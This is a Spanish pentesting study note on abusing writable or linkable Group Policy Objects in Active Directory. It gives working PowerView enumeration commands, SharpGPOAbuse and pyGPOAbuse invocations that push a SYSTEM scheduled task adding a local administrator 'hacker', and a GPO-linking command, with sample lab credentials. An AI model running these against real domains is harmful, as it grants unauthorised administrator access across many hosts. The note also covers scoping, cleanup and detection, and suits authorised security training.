---
tags:
  - Active-Directory
  - Windows
  - Linux
  - Pentesting/Post-Explotacion
Descripción: Abusar de permisos de escritura sobre una GPO (o del derecho a enlazarla) para ejecutar código, añadir admins locales o escalar sobre todos los equipos que la aplican
Fecha de actualización: 2026-11-22
Nota previa: "[[48 - Configuraciones erróneas varias]]"
Nota siguiente: "[[50 - Detección y OPSEC de GPO]]"
Area: "[[AD Abuso de GPO.base|Abuso de GPO]]"
---
---

<mark style="background: #ADCCFFA6;">Una GPO (Group Policy Object) aplica configuración a todos los equipos y usuarios de las unidades organizativas a las que está enlazada</mark>. Si puedes **modificar** una GPO —o enlazar una nueva a una OU—, puedes empujar lo que quieras (una tarea programada, un script de logon, un admin local, un derecho de usuario) a **todos** esos objetos a la vez. Es escalada y movimiento lateral masivo en un solo paso, y una misconfiguración de ACL más común de lo que parece.

# Por qué es tan potente

El alcance es lo que la hace peligrosa: <mark style="background: #FFB86CA6;">una GPO enlazada a la OU de servidores o workstations toca decenas o cientos de hosts</mark>. Con un `GenericWrite`/`WriteDACL` sobre **una** GPO de ese tipo, obtienes ejecución como `SYSTEM` en todos ellos en la siguiente aplicación de políticas (o forzándola). Y si uno de esos hosts tiene una sesión de `Domain Admin`, ya sabes cómo sigue ([[70 - OPSEC de credential access]]).

Dos permisos la habilitan:

- **Escritura sobre la GPO** (`GenericAll`/`GenericWrite`/`WriteDACL`/`WriteOwner` sobre el objeto GPO o sobre su `gPCFileSysPath` en SYSVOL) → modificas su contenido.
- **Derecho de enlace** (`WriteProperty` sobre `gPLink` de una OU) → enlazas una GPO maliciosa a esa OU.

<mark style="background: #FF5582A6;">BloodHound marca estas aristas como `GenericWrite`/`GenericAll` sobre nodos `GPO` y `GpLink` sobre OUs</mark> — una ruta "controlas una GPO que afecta a un servidor con sesión de DA" aparece en el grafo.

# Enumerar GPOs abusables

```powershell
# PowerView: GPOs y a qué OUs/equipos se aplican
Get-DomainGPO | select displayname,name,gpcfilesyspath
Get-DomainGPO -Identity "{GUID}" | Get-DomainOU
# Quién puede escribir una GPO
Get-DomainObjectAcl -Identity "VulnGPO" -ResolveGUIDs | ? {$_.ActiveDirectoryRights -match "WriteDacl|GenericWrite|GenericAll"}
# Dónde se aplica una GPO (equipos afectados)
Get-DomainGPOComputerLocalGroupMapping   # quién es admin local vía GPO
```

# Explotar: SharpGPOAbuse / pyGPOAbuse

La herramienta estándar en Windows es **`SharpGPOAbuse`**; en Linux, **`pyGPOAbuse`**. Lo que puedes empujar:

```powershell
# Windows — tarea programada inmediata que corre como SYSTEM en los equipos afectados
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "Update" --Author DOMAIN\admin \
    --Command "cmd.exe" --Arguments "/c net user hacker P@ss123! /add && net localgroup administrators hacker /add" \
    --GPOName "VulnGPO"
# ...o añadir directamente un admin local
.\SharpGPOAbuse.exe --AddLocalAdmin --UserAccount hacker --GPOName "VulnGPO"
```

```shell-session
# Linux — pyGPOAbuse (tarea inmediata como SYSTEM)
$ python3 pygpoabuse.py inlanefreight.local/forend:Klmcargo2 -gpo-id "GUID" \
    -command 'net localgroup administrators hacker /add' -taskname "Update" -description "..."
```

<mark style="background: #8000E1A6;">La *immediate scheduled task* se ejecuta en cuanto el equipo refresca la política</mark> (cada 90-120 min, o forzado con `gpupdate /force` si tienes acceso). Alternativas que la herramienta soporta: scripts de logon/startup, añadir un derecho de usuario (`SeDebugPrivilege`, `SeBackupPrivilege`) a tu cuenta sobre los hosts afectados — a veces más sigiloso que un admin local.

# Enlazar una GPO maliciosa a una OU

Si no puedes escribir una GPO existente pero tienes `WriteProperty` sobre el `gPLink` de una OU, creas una GPO tuya y la enlazas a esa OU. Requiere permiso para crear GPOs (o abusar una que ya controlas) y el derecho de enlace:

```powershell
New-GPO -Name "Evil" | New-GPLink -Target "OU=Servers,DC=inlanefreight,DC=local"
```

> [!warning]+ El alcance es un riesgo operativo, no solo un poder
> Una GPO enlazada a una OU grande ejecuta tu payload en **todos** los equipos de esa OU — potencialmente cientos. En un engagement eso es ruido masivo y riesgo de romper producción. <mark style="background: #FF5582A6;">Acota siempre: enlaza a una OU pequeña, o filtra la GPO por seguridad (Security Filtering) a un único equipo objetivo</mark>, en vez de dispararla contra medio dominio. Documenta cada cambio para revertirlo.

> [!warning]+ Limpieza y detección
> Revierte: borra la tarea/el admin/el enlace que añadiste. La telemetría y la OPSEC (cambios en SYSVOL, `5136`/`5137`, la ejecución resultante) están en [[50 - Detección y OPSEC de GPO]].
>
> Fuentes: [SharpGPOAbuse](https://github.com/FSecureLABS/SharpGPOAbuse), [pyGPOAbuse](https://github.com/Hackndo/pyGPOAbuse), [PowerView GPO functions](https://powersploit.readthedocs.io/). Abuso de ACLs genérico en [[30 - Tácticas de abuso de ACLs]].
